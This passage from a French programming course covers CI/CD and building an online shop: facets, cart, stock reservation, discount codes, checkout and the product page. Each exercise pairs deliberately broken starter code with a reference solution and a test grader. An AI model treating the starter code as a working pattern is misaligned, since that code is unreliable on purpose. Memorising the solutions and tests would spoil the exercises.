Du plus rapide au plus lent. Une faute de style se voit en 10 secondes ; inutile d'attendre 4 minutes de tests pour l'apprendre.
## Rendre la vérification obligatoire
Sur GitHub, protège `main` : personne n'y fusionne si la vérification est rouge, toi compris.
## Les secrets
Ils vont dans **Settings → Secrets**, puis `${{ secrets.CLE }}`. Une demande de fusion venue d'une copie de ton dépôt n'y a pas accès, et c'est voulu.
> Une vérification rouge pendant trois jours ne sert plus à rien : tout le monde l'ignore. Répare-la avant tout le reste.
@points
- Écrire un fichier de vérification
- Ranger les étapes du plus rapide au plus lent
- Protéger la branche `main`
- Réussir l'exercice de la chaîne
@exercice js
Écris `lancer(etapes, executer)`, le cœur d'un outil d'intégration. Chaque étape : `{ nom, toujours?, facultative? }`. `executer(nom)` est une promesse qui échoue si l'étape échoue. Les étapes passent l'une après l'autre. Après un échec, les suivantes sont `"passee"`, sauf celles marquées `toujours`. L'échec d'une étape `facultative` donne `"avertissement"` et n'arrête rien. Rends `{ reussi, resultats: [{ nom, etat }] }`, avec les états `"ok"`, `"echec"`, `"avertissement"`, `"passee"`.
@depart
async function lancer(etapes, executer) {
  const resultats = await Promise.all(etapes.map((e) => executer(e.nom)));
  return { reussi: true, resultats };
}
@solution
async function lancer(etapes, executer) {
  const resultats = [];
  let reussi = true;
  for (const { nom, toujours, facultative } of etapes) {
    if (!reussi && !toujours) {
      resultats.push({ nom, etat: "passee" });
      continue;
    }
    try {
      await executer(nom);
      resultats.push({ nom, etat: "ok" });
    } catch {
      resultats.push({ nom, etat: facultative ? "avertissement" : "echec" });
      if (!facultative) reussi = false;
    }
  }
  return { reussi, resultats };
}
@tests
const avec = (...rates) => { const vues = []; return { vues, f: async (n) => { vues.push(`>${n}`); await pause(5); vues.push(n); if (rates.includes(n)) throw new Error(n); } }; };
const E = [{ nom: "style", facultative: true }, { nom: "tests" }, { nom: "build" }, { nom: "nettoyage", toujours: true }];
const etats = (r) => r.resultats.map((x) => x.etat);
test("Tout va bien, l’une après l’autre", async () => { const a = avec(); const r = await lancer(E, a.f); egal([r.reussi, etats(r)], [true, ["ok", "ok", "ok", "ok"]]); egal(a.vues.slice(0, 4), [">style", "style", ">tests", "tests"]); });
test("Un échec arrête, le nettoyage passe quand même", async () => { const a = avec("tests"); const r = await lancer(E, a.f); egal([r.reussi, etats(r)], [false, ["ok", "echec", "passee", "ok"]]); ok(!a.vues.includes(">build"), "build a été lancé"); });
test("Une étape facultative n’arrête rien", async () => { const r = await lancer(E, avec("style").f); egal([r.reussi, etats(r)], [true, ["avertissement", "ok", "ok", "ok"]]); });
test("Un nettoyage raté compte comme un échec", async () => { const r = await lancer(E, avec("nettoyage").f); egal([r.reussi, etats(r).at(-1)], [false, "echec"]); });

# 160 | CI/CD : livrer sans trembler
Livrer dix petites fois par semaine est plus sûr qu'une grosse fois par mois. Si quelque chose casse, tu sais quoi : ce que tu viens de changer.
## Le trajet d'un changement
1. Une branche courte, un ou deux jours au plus.
2. Une demande de fusion : vérification automatique, puis relecture.
3. Une adresse d'aperçu pour essayer.
4. Fusion dans `main`, mise en ligne automatique.
5. Dix minutes à surveiller les erreurs.
## Revenir en arrière
C'est le geste le plus important, et on ne le répète jamais assez. L'hébergeur garde les versions d'avant : un clic, et l'ancienne revient. Avec Git : `git revert`, qui **ajoute** un commit contraire, sans réécrire l'histoire.
## Un interrupteur
Mets la nouveauté en ligne, éteinte. Allume-la pour toi, puis pour 10 % des gens, puis pour tous. Un problème ? Tu l'éteins sans rien remettre en ligne.
Une même personne doit toujours tomber du même côté : on calcule sa place à partir de son identifiant.
## Numéroter
`2.4.1` : **2** = quelque chose casse pour l'utilisateur, **4** = une nouveauté, **1** = une correction.
> Les migrations de base passent **avant** le code qui en a besoin, et l'ancien code doit encore marcher avec (jour 128).
@points
- Livrer par petites branches
- Savoir revenir en arrière en une minute
- Allumer une nouveauté peu à peu
- Réussir l'exercice des livraisons
@exercice js
Écris `suivante(version, messages)` : la prochaine version d'après les messages de commit. Un message avec `!:` ou `BREAKING CHANGE` → majeure ; sinon `feat:` ou `feat(x):` → mineure ; sinon `fix:` → correctif ; sinon, version inchangée. Une hausse remet les nombres de droite à 0. Puis `active(reglage, membreId)`, avec `{ nom, pourcent, membres }` : vrai pour ceux de `membres`, et pour environ `pourcent` % des autres. La réponse est **stable**, augmente avec `pourcent` sans éteindre personne, et diffère d'un `nom` à l'autre.
@depart
function suivante(version, messages) {
  return version;
}

function active({ nom, pourcent, membres = [] }, membreId) {
  return Math.random() * 100 < pourcent;
}
@solution
function suivante(version, messages) {
  const [majeure, mineure, correctif] = version.split(".").map(Number);
  const un = (motif) => messages.some((m) => motif.test(m));
  if (un(/^\w+(\([^)]*\))?!:|BREAKING CHANGE/)) return `${majeure + 1}.0.0`;
  if (un(/^feat(\([^)]*\))?:/)) return `${majeure}.${mineure + 1}.0`;
  if (un(/^fix(\([^)]*\))?:/)) return `${majeure}.${mineure}.${correctif + 1}`;
  return version;
}

function place(texte) {
  let h = 2166136261;
  for (const lettre of texte) h = Math.imul(h ^ lettre.codePointAt(0), 16777619);
  h = Math.imul(h ^ (h >>> 15), 2246822507);
  return ((h ^ (h >>> 13)) >>> 0) % 100;
}

function active({ nom, pourcent, membres = [] }, membreId) {
  return membres.includes(membreId) || place(`${nom}:${membreId}`) < pourcent;
}
@tests
test("Quel nombre monte ?", () => egal([suivante("2.4.1", ["fix: menu"]), suivante("2.4.1", ["fix: menu", "feat(fil): photos"]), suivante("2.4.1", ["feat!: nouvelle API"]), suivante("2.4.1", ["docs: lisez-moi"]), suivante("1.9.9", ["fix(x)!: y"])], ["2.4.2", "2.5.0", "3.0.0", "2.4.1", "2.0.0"]));
test("Un mot au milieu ne compte pas", () => egal(suivante("1.0.0", ["docs: explique feat: et fix:"]), "1.0.0"));
const ids = Array.from({ length: 2000 }, (_, i) => `m${i}`); const qui = (nom, pourcent) => ids.filter((id) => active({ nom, pourcent }, id));
test("Zéro, cent, et les invités", () => { egal([qui("x", 0).length, qui("x", 100).length], [0, 2000]); egal(active({ nom: "x", pourcent: 0, membres: ["m5"] }, "m5"), true); });
test("Environ 20 %", () => { const n = qui("fil", 20).length; ok(n > 300 && n < 500, `${n} sur 2000`); });
test("Stable, et personne ne s’éteint quand on monte", () => { egal(qui("fil", 20), qui("fil", 20)); const large = new Set(qui("fil", 50)); ok(qui("fil", 20).every((id) => large.has(id)), "quelqu’un a perdu la nouveauté"); });
test("Deux nouveautés, deux groupes différents", () => ok(qui("a", 20).filter((id) => active({ nom: "b", pourcent: 20 }, id)).length < 200, "toujours les mêmes personnes"));

# 161 | Boutique : le catalogue
Sept jours pour une vraie boutique en ligne. Tu connais déjà chaque morceau ; ici, on les assemble. Premier morceau : montrer les produits.
## Un produit n'est pas si simple
Un T-shirt existe en 3 tailles et 2 couleurs : 6 **variantes**, chacune avec son stock et parfois son prix.
```
{
  _id, nom: "T-shirt DevNet", slug: "t-shirt-devnet",
  variantes: [
    { ref: "TS-M-NOIR", taille: "M", couleur: "noir", prix: 8000, stock: 4 },
    { ref: "TS-L-NOIR", taille: "L", couleur: "noir", prix: 8000, stock: 0 },
  ],
}
```
Ce qui se vend, c'est la **variante**. Le panier garde sa référence, jamais « le T-shirt ».
## Des filtres qui aident
À côté de chaque choix, montre combien de produits il donnerait : « Noir (12) ». La personne ne tombe jamais sur une page vide. On appelle cela des **facettes**.
## L'adresse garde les filtres
`/boutique?couleur=noir&tri=prix` : on peut revenir en arrière, partager, garder en favori. Les filtres vivent dans l'adresse, pas seulement dans un état React.
> « Épuisé » est une information. Montre la variante, grisée, avec « Me prévenir ». La cacher fait croire qu'elle n'existe pas.
@points
- Ranger des variantes avec leur stock
- Compter les produits de chaque filtre
- Garder les filtres dans l'adresse
- Réussir l'exercice des facettes
@exercice js
Écris `filtrer(produits, { couleurs, max, enStock })` : un produit reste si **une même** variante respecte tous les critères donnés (`couleurs` : tableau). Puis `facettes(produits, filtres)`, qui rend `{ couleur: nombre }` : le nombre de produits que l'on aurait en choisissant cette seule couleur, en gardant les **autres** filtres. Enfin `enAdresse(filtres)` et `depuisAdresse(texte)`, qui se répondent : `"?couleur=noir&couleur=rouge&max=9000&stock=1"`, sans les filtres vides.
@depart
function filtrer(produits, { couleurs = [], max, enStock } = {}) {
  return produits.filter((p) => p.variantes.some((v) => couleurs.includes(v.couleur)));
}

function facettes(produits, filtres) {
  return {};
}

function enAdresse(filtres) {
  return "";
}

function depuisAdresse(texte) {
  return {};
}
@solution
const convient = ({ couleurs = [], max, enStock }) => (v) =>
  (couleurs.length === 0 || couleurs.includes(v.couleur)) && (max === undefined || v.prix <= max) && (!enStock || v.stock > 0);

function filtrer(produits, filtres = {}) {
  return produits.filter((p) => p.variantes.some(convient(filtres)));
}

function facettes(produits, filtres = {}) {
  const couleurs = new Set(produits.flatMap((p) => p.variantes.map((v) => v.couleur)));
  return Object.fromEntries([...couleurs].map((c) => [c, filtrer(produits, { ...filtres, couleurs: [c] }).length]));
}

function enAdresse({ couleurs = [], max, enStock }) {
  const p = new URLSearchParams(couleurs.map((c) => ["couleur", c]));
  if (max !== undefined) p.set("max", max);
  if (enStock) p.set("stock", "1");
  const texte = p.toString();
  return texte && `?${texte}`;
}

function depuisAdresse(texte) {
  const p = new URLSearchParams(texte);
  const filtres = { couleurs: p.getAll("couleur"), enStock: p.get("stock") === "1" };
  const max = Number(p.get("max"));
  return max > 0 ? { ...filtres, max } : filtres;
}
@tests
const v = (couleur, prix, stock) => ({ couleur, prix, stock });
const P = [{ nom: "T-shirt", variantes: [v("noir", 8000, 0), v("rouge", 8000, 3)] }, { nom: "Sac", variantes: [v("noir", 15000, 2)] }, { nom: "Stylo", variantes: [v("bleu", 500, 9), v("noir", 500, 5)] }];
const noms = (f) => filtrer(P, f).map((p) => p.nom);
test("Chaque filtre seul", () => egal([noms({}), noms({ couleurs: ["rouge", "bleu"] }), noms({ max: 8000 })], [["T-shirt", "Sac", "Stylo"], ["T-shirt", "Stylo"], ["T-shirt", "Stylo"]]));
test("Une même variante doit tout respecter", () => egal(noms({ couleurs: ["noir"], enStock: true }), ["Sac", "Stylo"]));
test("Les facettes gardent les autres filtres", () => { egal(facettes(P, { max: 9000, couleurs: ["bleu"] }), { noir: 2, rouge: 1, bleu: 1 }); egal(facettes(P, { enStock: true }), { noir: 2, rouge: 1, bleu: 1 }); });
test("L’adresse", () => egal([enAdresse({ couleurs: ["noir", "rouge"], max: 9000, enStock: true }), enAdresse({ couleurs: [] })], ["?couleur=noir&couleur=rouge&max=9000&stock=1", ""]));
test("L’aller-retour", () => { const f = { couleurs: ["bleu nuit", "noir"], max: 500, enStock: true }; egal(depuisAdresse(enAdresse(f)), f); egal(depuisAdresse("?max=abc"), { couleurs: [], enStock: false }); });

# 162 | Boutique : le panier
Le panier semble être un tableau. C'est en fait un petit programme avec des règles, et chaque oubli coûte une vente.
## Les règles
1. Ajouter deux fois le même article augmente la quantité, sans nouvelle ligne.
2. On ne dépasse pas le stock.
3. Mettre la quantité à 0 retire la ligne.
4. Le total se **calcule**, il ne se range pas.
## Il survit
Une personne remplit son panier dans le bus et finit le soir. Garde-le dans `localStorage` pour un visiteur, en base pour un membre. À la connexion, **réunis** les deux : perdre un panier est impardonnable.
## Il vieillit
Entre-temps, un prix a changé, un article est épuisé. À l'ouverture, relis tout auprès du serveur, et **dis** ce qui a changé : « Le café est passé de 500 à 550 F. »
> Un `reducer` convient bien ici : des actions nommées, un état, aucune surprise. Et il se teste sans écran.
@points
- Écrire les règles avant le code
- Calculer le total à chaque affichage
- Réunir le panier du visiteur et celui du membre
- Réussir l'exercice du panier
@exercice js
Un panier est un objet `{ ref: quantite }`. Écris `panierSuivant(panier, action)` pour `{ type: "ajouter", ref, quantite?, stock }` (1 par défaut, plafonné à `stock`), `{ type: "fixer", ref, quantite, stock }` (0 retire), `{ type: "vider" }`. Puis `reunir(a, b)` (la plus grande quantité). Puis `rafraichir(panier, catalogue)`, où `catalogue` est `{ ref: { nom, prix, stock } }` : rend `{ panier, total, avis }`, en retirant ce qui n'existe plus ou est épuisé et en réduisant au stock ; `avis` contient une phrase avec le nom (ou la réf.) par changement. Rien n'est modifié sur place.
@depart
function panierSuivant(panier, action) {
  if (action.type === "ajouter") panier[action.ref] = 1;
  return panier;
}

function reunir(a, b) {
  return { ...a, ...b };
}

function rafraichir(panier, catalogue) {
  return { panier, total: 0, avis: [] };
}
@solution
function fixer(panier, ref, quantite) {
  const { [ref]: _, ...reste } = panier;
  return quantite > 0 ? { ...panier, [ref]: quantite } : reste;
}

function panierSuivant(panier, { type, ref, quantite = 1, stock }) {
  switch (type) {
    case "ajouter":
      return fixer(panier, ref, Math.min((panier[ref] ?? 0) + quantite, stock));
    case "fixer":
      return fixer(panier, ref, Math.min(quantite, stock));
    case "vider":
      return {};
    default:
      throw new Error(`Action inconnue : ${type}`);
  }
}

function reunir(a, b) {
  const refs = new Set([...Object.keys(a), ...Object.keys(b)]);
  return Object.fromEntries([...refs].map((ref) => [ref, Math.max(a[ref] ?? 0, b[ref] ?? 0)]));
}

function rafraichir(panier, catalogue) {
  const suite = {};
  const avis = [];
  let total = 0;
  for (const [ref, quantite] of Object.entries(panier)) {
    const article = catalogue[ref];
    if (!article || article.stock === 0) {
      avis.push(`${article?.nom ?? ref} n'est plus disponible.`);
      continue;
    }
    if (quantite > article.stock) avis.push(`${article.nom} : il n'en reste que ${article.stock}.`);
    suite[ref] = Math.min(quantite, article.stock);
    total += suite[ref] * article.prix;
  }
  return { panier: suite, total, avis };
}
@tests
const vide = Object.freeze({}); const joue = (...a) => a.reduce(panierSuivant, vide);
test("Ajouter cumule, sans dépasser le stock", () => egal(joue({ type: "ajouter", ref: "a", stock: 3 }, { type: "ajouter", ref: "a", quantite: 5, stock: 3 }, { type: "ajouter", ref: "b", stock: 9 }), { a: 3, b: 1 }));
test("Rien à ajouter si c’est épuisé", () => egal(joue({ type: "ajouter", ref: "a", stock: 0 }), {}));
test("Fixer, retirer, vider", () => { const p = Object.freeze({ a: 2, b: 1 }); egal(panierSuivant(p, { type: "fixer", ref: "a", quantite: 0, stock: 5 }), { b: 1 }); egal(panierSuivant(p, { type: "fixer", ref: "b", quantite: 9, stock: 4 }), { a: 2, b: 4 }); egal(panierSuivant(p, { type: "vider" }), {}); });
test("Réunir deux paniers", () => egal(reunir({ a: 2, b: 1 }, { b: 3, c: 1 }), { a: 2, b: 3, c: 1 }));
test("Rafraîchir dit ce qui a changé", () => { const r = rafraichir(Object.freeze({ a: 5, b: 1, c: 2, x9: 1 }), { a: { nom: "Café", prix: 500, stock: 3 }, b: { nom: "Riz", prix: 1000, stock: 0 }, c: { nom: "Pain", prix: 200, stock: 9 } }); egal([r.panier, r.total, r.avis.length], [{ a: 3, c: 2 }, 1900, 3]); ok(["Café", "Riz", "x9"].every((n) => r.avis.some((t) => t.includes(n))), "un avis ne nomme pas l’article"); });

# 163 | Boutique : réserver le stock
Il reste **un** sac. Deux personnes paient au même moment. Sans précaution, tu as vendu deux fois le même objet.
## Quand retirer du stock ?
| Moment | Problème |
|---|---|
| à l'ajout au panier | des paniers oubliés bloquent tout |
| après le paiement | on a encaissé sans avoir l'objet |
| **au début du paiement, pour 15 minutes** | le bon compromis |
C'est une **réservation** : retirée du stock, mais rendue si le paiement n'arrive pas.
## Tout ou rien
Une commande de trois articles : s'il en manque un, on ne réserve **aucun** des trois. En base, c'est une **transaction** ; en cas d'échec, tout est annulé.
```
await session.withTransaction(async () => {
  // plusieurs updateOne, toutes avec { session }
});
```
Sans transaction, on **compense** : si la troisième réservation échoue, on rend les deux premières.
## Rendre ce qui a expiré
Une tâche passe chaque minute et rend les réservations dépassées. Elle peut passer deux fois : rends le stock seulement si l'état passe vraiment de `tenue` à `rendue`.
> Le paiement arrive à la 16e minute ? Vérifie s'il reste du stock. Sinon, rembourse et explique. Ce cas arrive, prévois-le.
@points
- Choisir le moment où l'on réserve
- Garantir le « tout ou rien »
- Rendre les réservations expirées une seule fois
- Réussir l'exercice de réservation
@exercice node
Écris, avec les collections `stocks` (`{ _id: ref, reste }`) et `reservations` : `reserver(lignes, maintenant)` (`lignes : { ref: quantite }`), qui rend l'identifiant de la réservation (expire dans 15 minutes) ou `null` si **un** article manque, sans rien garder bloqué ; `confirmer(id)`, `true` une seule fois et seulement si elle est encore `tenue` ; `liberer(maintenant)`, qui rend le stock des réservations tenues et expirées, et le nombre libéré, même si deux appels tournent en même temps.
@avant
bdd("j163").collection("stocks").insertMany([{ _id: "sac", reste: 1 }, { _id: "cafe", reste: 10 }, { _id: "riz", reste: 4 }]);
@depart
import { MongoClient } from "mongodb";

const base = new MongoClient(process.env.MONGODB_URI).db("j163");
const stocks = base.collection("stocks");
const reservations = base.collection("reservations");

export async function reserver(lignes, maintenant) {
  for (const [ref, n] of Object.entries(lignes)) await stocks.updateOne({ _id: ref }, { $inc: { reste: -n } });
  const { insertedId } = await reservations.insertOne({ lignes });
  return insertedId;
}
export async function confirmer(id) {
  return true;
}
export async function liberer(maintenant) {
  return 0;
}
@solution
import { MongoClient } from "mongodb";

const base = new MongoClient(process.env.MONGODB_URI).db("j163");
const stocks = base.collection("stocks");
const reservations = base.collection("reservations");
const DUREE = 15 * 60_000;

async function prendre(ref, n) {
  const { modifiedCount } = await stocks.updateOne({ _id: ref, reste: { $gte: n } }, { $inc: { reste: -n } });
  return modifiedCount === 1;
}
async function rendre(lignes) {
  for (const [ref, n] of lignes) await stocks.updateOne({ _id: ref }, { $inc: { reste: n } });
}

export async function reserver(lignes, maintenant) {
  const pris = [];
  for (const [ref, n] of Object.entries(lignes)) {
    if (!(await prendre(ref, n))) {
      await rendre(pris);
      return null;
    }
    pris.push([ref, n]);
  }
  const { insertedId } = await reservations.insertOne({ lignes, etat: "tenue", expire: maintenant + DUREE });
  return insertedId;
}

export async function confirmer(id) {
  const { modifiedCount } = await reservations.updateOne({ _id: id, etat: "tenue" }, { $set: { etat: "payee" } });
  return modifiedCount === 1;
}

export async function liberer(maintenant) {
  const finies = await reservations.find({ etat: "tenue", expire: { $lte: maintenant } }).toArray();
  let nombre = 0;
  for (const { _id, lignes } of finies) {
    const { modifiedCount } = await reservations.updateOne({ _id, etat: "tenue" }, { $set: { etat: "rendue" } });
    if (modifiedCount === 0) continue;
    await rendre(Object.entries(lignes));
    nombre += 1;
  }
  return nombre;
}
@tests
const reste = async () => Object.fromEntries((await bdd("j163").collection("stocks").find({}).toArray()).map((s) => [s._id, s.reste])); const M = 60000; let a, b;
test("Un seul sac, deux personnes au même instant", async () => { const r = await Promise.all([reserver({ sac: 1 }, 0), reserver({ sac: 1 }, 0)]); egal(r.filter(Boolean).length, 1); a = r.find(Boolean); egal((await reste()).sac, 0); });
test("Tout ou rien", async () => { egal(await reserver({ cafe: 2, riz: 5 }, 0), null); egal(await reste(), { sac: 0, cafe: 10, riz: 4 }); egal(await reserver({ cafe: 1, inconnu: 1 }, 0), null); egal((await reste()).cafe, 10); });
test("Confirmer une seule fois", async () => { b = await reserver({ cafe: 3, riz: 1 }, 0); egal([await confirmer(b), await confirmer(b)], [true, false]); });
test("Avant 15 minutes, rien n’est rendu", async () => egal(await liberer(14 * M), 0));
test("Après, le stock revient une seule fois", async () => { const n = await Promise.all([liberer(15 * M), liberer(15 * M)]); egal(n[0] + n[1], 1); egal(await reste(), { sac: 1, cafe: 7, riz: 3 }); });
test("Trop tard pour confirmer une réservation rendue", async () => egal(await confirmer(a), false));

# 164 | Boutique : livraison et codes de réduction
Le total d'une commande suit un ordre précis. Change l'ordre, et tu changes le prix.
1. La somme des articles.
2. La réduction.
3. La livraison, calculée sur le montant **après** réduction.
4. Le total. Les taxes suivent la règle de ton pays.
Écris cet ordre une fois, dans une fonction, sur le **serveur**. L'écran l'affiche, il ne le décide pas.
## Un code de réduction
Il a une forme (pourcentage ou montant), une date de fin, un minimum d'achat, un nombre d'usages. Chaque refus a sa phrase :
| Refus | Message |
|---|---|
| inconnu | « Ce code n'existe pas. » |
| expiré | « Ce code a expiré le 3 mars. » |
| minimum | « Ajoute 2 000 F pour l'utiliser. » |
Le troisième message fait vendre. « Code invalide » fait partir.
## Les bords
Une réduction de 5 000 F sur un panier de 3 000 F : le total est 0, jamais −2 000. Un pourcentage s'arrondit à l'unité de la monnaie.
> Limite les essais de codes : quelqu'un écrira un programme pour les deviner.
@points
- Écrire l'ordre du calcul
- Donner une raison claire à chaque refus
- Empêcher un total négatif
- Réussir l'exercice du total
@exercice js
Écris `calculer({ lignes, code, zone, date }, { codes, zones })`. `lignes` : `{ prix, quantite }`. `codes[nom]` : `{ type: "pourcent" | "montant", valeur, fin, minimum? }` ; le nom se lit sans tenir compte des majuscules ni des espaces autour. `zones[zone]` : `{ prix, gratuitDes }`. Rends `{ articles, reduction, livraison, total, message }`. `message` vaut `null`, « Ce code n'existe pas. », « Ce code a expiré. » (après `fin`, dates ISO), ou « Ajoute N F pour l'utiliser. ». Un code refusé ne bloque pas le calcul. Zone inconnue : erreur.
@depart
function calculer({ lignes, code, zone, date }, { codes, zones }) {
  const articles = lignes.reduce((s, l) => s + l.prix, 0);
  const reduction = codes[code].valeur;
  return { articles, reduction, livraison: zones[zone].prix, total: articles - reduction, message: null };
}
@solution
function refus(regle, articles, date) {
  if (!regle) return "Ce code n'existe pas.";
  if (date > regle.fin) return "Ce code a expiré.";
  const manque = (regle.minimum ?? 0) - articles;
  return manque > 0 ? `Ajoute ${manque} F pour l'utiliser.` : null;
}

function calculer({ lignes, code, zone, date }, { codes, zones }) {
  if (!Object.hasOwn(zones, zone)) throw new Error("Zone de livraison inconnue");
  const articles = lignes.reduce((s, l) => s + l.prix * l.quantite, 0);

  const nom = code?.trim().toUpperCase();
  const regle = nom && Object.hasOwn(codes, nom) ? codes[nom] : undefined;
  const message = nom ? refus(regle, articles, date) : null;
  let reduction = 0;
  if (regle && !message) {
    reduction = regle.type === "pourcent" ? Math.round((articles * regle.valeur) / 100) : Math.min(regle.valeur, articles);
  }

  const apres = articles - reduction;
  const livraison = apres >= zones[zone].gratuitDes ? 0 : zones[zone].prix;
  return { articles, reduction, livraison, total: apres + livraison, message };
}
@tests
const R = { codes: { AWA10: { type: "pourcent", valeur: 10, fin: "2026-12-31" }, CADEAU: { type: "montant", valeur: 5000, fin: "2026-12-31" }, GROS: { type: "montant", valeur: 1000, fin: "2026-12-31", minimum: 20000 }, VIEUX: { type: "pourcent", valeur: 50, fin: "2026-01-01" } }, zones: { brazza: { prix: 1000, gratuitDes: 10000 } } };
const c = (prix, quantite, code) => calculer({ lignes: [{ prix, quantite }], code, zone: "brazza", date: "2026-12-27" }, R);
test("Sans code", () => egal(c(1500, 2), { articles: 3000, reduction: 0, livraison: 1000, total: 4000, message: null }));
test("Un pourcentage arrondi", () => egal(c(1005, 1, " awa10 "), { articles: 1005, reduction: 101, livraison: 1000, total: 1904, message: null }));
test("La livraison se juge après la réduction", () => { egal(c(10000, 1).livraison, 0); egal(c(10000, 1, "AWA10").livraison, 1000); });
test("Jamais de total négatif", () => egal(c(3000, 1, "CADEAU").total, 1000));
test("Chaque refus a sa raison, et le total reste juste", () => { egal([c(3000, 1, "ZZZ").message, c(3000, 1, "VIEUX").message, c(15000, 1, "GROS").message, c(3000, 1, "constructor").message], ["Ce code n'existe pas.", "Ce code a expiré.", "Ajoute 5000 F pour l'utiliser.", "Ce code n'existe pas."]); egal(c(3000, 1, "VIEUX").total, 4000); });
test("Zone inconnue", () => leve(() => calculer({ lignes: [], zone: "lune", date: "2026-12-27" }, R)));

# 165 | Boutique : passer commande
On réunit tout : panier, stock, total, paiement. Une seule fonction dirige l'ensemble, et prévoit ce qui peut échouer à **chaque** étape.
| Étape | Si elle échoue |
|---|---|
| 1. relire le panier et les prix | on montre ce qui a changé |
| 2. réserver le stock | on dit ce qui manque |
| 3. créer la commande `en_attente` | on rend le stock |
| 4. demander le paiement | on rend le stock, commande `annulee` |
| 5. recevoir le webhook | on confirme, on envoie le reçu |
| 6. envoyer l'e-mail | on réessaie plus tard, **sans** annuler la vente |
## Dépendre de contrats, pas de détails
La fonction reçoit `stock`, `commandes`, `paiement` en paramètres. En production, les vrais. En test, des faux de trois lignes. C'est l'**injection de dépendances** : un grand mot pour une idée simple.
## L'e-mail n'est pas la vente
Si l'e-mail échoue, le client a quand même payé. Range « à envoyer » dans une file, et un programme s'en occupe.
> Une panne au milieu est normale. Un système solide n'est pas celui qui ne tombe jamais : c'est celui qui sait dans quel état il est après être tombé.
@points
- Écrire quoi faire si chaque étape échoue
- Recevoir ses dépendances en paramètre
- Mettre les e-mails dans une file
- Réussir l'exercice de l'orchestration
@exercice js
Écris `creerCaisse({ stock, commandes, paiement, file })`. `commander({ lignes, total })` : `stock.reserver(lignes)` rend un identifiant ou `null` (alors erreur « Un article n'est plus disponible ») ; `commandes.creer({ lignes, total, reservation, statut: "en_attente" })` rend `{ id, … }` ; `paiement.demander(id, total)` rend une adresse. Si la création ou le paiement échoue : `stock.liberer(reservation)`, commande passée à `"annulee"` si elle existe, et l'erreur d'origine remonte. Rends `{ id, adresse }`. Puis `payee(id)` : statut `"payee"`, `stock.confirmer(reservation)` et `file.ajouter({ type: "recu", commande: id })`, **une seule fois**. `commandes.lire(id)` et `commandes.changer(id, statut)` existent.
@depart
function creerCaisse({ stock, commandes, paiement, file }) {
  return {
    async commander({ lignes, total }) {
      const reservation = await stock.reserver(lignes);
      const commande = await commandes.creer({ lignes, total, reservation, statut: "en_attente" });
      return { id: commande.id, adresse: await paiement.demander(commande.id, total) };
    },
    async payee(id) {
      await commandes.changer(id, "payee");
    },
  };
}
@solution
function creerCaisse({ stock, commandes, paiement, file }) {
  return {
    async commander({ lignes, total }) {
      const reservation = await stock.reserver(lignes);
      if (!reservation) throw new Error("Un article n'est plus disponible");
      let commande;
      try {
        commande = await commandes.creer({ lignes, total, reservation, statut: "en_attente" });
        return { id: commande.id, adresse: await paiement.demander(commande.id, total) };
      } catch (erreur) {
        await stock.liberer(reservation);
        if (commande) await commandes.changer(commande.id, "annulee");
        throw erreur;
      }
    },
    async payee(id) {
      const commande = await commandes.lire(id);
      if (commande?.statut !== "en_attente") return;
      await commandes.changer(id, "payee");
      await stock.confirmer(commande.reservation);
      await file.ajouter({ type: "recu", commande: id });
    },
  };
}
@tests
const monde = ({ stockVide, creation, reseau } = {}) => { const j = []; const C = new Map(); return { j, C, stock: { reserver: async () => (stockVide ? null : "r1"), liberer: async (r) => j.push(`libérer ${r}`), confirmer: async (r) => j.push(`confirmer ${r}`) }, commandes: { creer: async (c) => { if (creation) throw new Error("base"); C.set(1, { ...c, id: 1 }); return C.get(1); }, lire: async (id) => C.get(id), changer: async (id, statut) => { C.set(id, { ...C.get(id), statut }); } }, paiement: { demander: async (id, t) => { if (reseau) throw new Error("réseau"); return `https://payer.test/${id}/${t}`; } }, file: { ajouter: async (m) => j.push(`${m.type} ${m.commande}`) } }; };
const achat = { lignes: { sac: 1 }, total: 9000 };
test("Le trajet normal", async () => { const m = monde(); egal(await creerCaisse(m).commander(achat), { id: 1, adresse: "https://payer.test/1/9000" }); egal([m.C.get(1).statut, m.j], ["en_attente", []]); });
test("Stock épuisé : aucune commande", async () => { const m = monde({ stockVide: true }); const e = await leve(() => creerCaisse(m).commander(achat)); egal([e.message, m.C.size], ["Un article n'est plus disponible", 0]); });
test("La création échoue : le stock revient", async () => { const m = monde({ creation: true }); egal((await leve(() => creerCaisse(m).commander(achat))).message, "base"); egal(m.j, ["libérer r1"]); });
test("Le paiement échoue : stock rendu, commande annulée", async () => { const m = monde({ reseau: true }); egal((await leve(() => creerCaisse(m).commander(achat))).message, "réseau"); egal([m.j, m.C.get(1).statut], [["libérer r1"], "annulee"]); });
test("Payée une seule fois, même prévenu deux fois", async () => { const m = monde(); const c = creerCaisse(m); await c.commander(achat); await c.payee(1); await c.payee(1); egal([m.C.get(1).statut, m.j], ["payee", ["confirmer r1", "recu 1"]]); });
test("Une commande inconnue ne casse rien", async () => { const m = monde(); await creerCaisse(m).payee(99); egal(m.j, []); });

# 166 | Boutique : la fiche produit
C'est ici que la personne décide. Elle ne peut pas toucher l'objet : à toi de répondre à ses questions avant qu'elle ne les pose.
## Dans l'ordre où elle regarde
1. Des photos nettes, dont une avec l'objet **dans une main**, pour la taille.
2. Le nom et le prix. Sans chercher.
3. Le choix : taille, couleur, avec ce qui est épuisé.
4. Quand et comment elle le recevra, et si elle peut le rendre.
5. L'avis d'autres clients, les mauvais compris.
## Choisir une variante
Quand « M » est choisi, dis tout de suite quelles couleurs existent en M. Une combinaison impossible se voit **avant** le clic, pas après.
Des boutons radio font cela très bien : le clavier et les lecteurs d'écran savent déjà s'en servir.
## Être trouvé
Un titre par page, une description, et des données structurées (`schema.org/Product`) : le prix et la note apparaissent dans les résultats de recherche.
## Honnêteté
« Plus que 2 en stock » n'est acceptable que si c'est vrai. Les fausses urgences et les faux avis sont interdits dans beaucoup de pays, et détruisent la confiance partout.
> Pèse tes photos : une image de 4 Mo coûte de l'argent à quelqu'un qui paie ses données. AVIF ou WebP, en plusieurs tailles.
@points
- Répondre aux questions avant l'achat
- Montrer les combinaisons impossibles
- Alléger les images
- Réussir l'exercice du choix
@exercice react
Écris `Choix({ variantes, ajouter })`, avec `{ ref, taille, couleur, prix, stock }`. Deux `fieldset` (`legend` : « Taille », « Couleur ») de boutons radio. Une option est désactivée si aucune variante **en stock** ne la permet avec l'autre choix déjà fait. Rien n'est choisi au départ : le bouton dit « Choisis une taille et une couleur » et est désactivé. Une fois les deux choisis, il dit `Ajouter — 8000 F` et appelle `ajouter(ref)`.
@depart
import { useState } from "react";

export default function Choix({ variantes, ajouter }) {
  const [ref, setRef] = useState(variantes[0].ref);
  return (
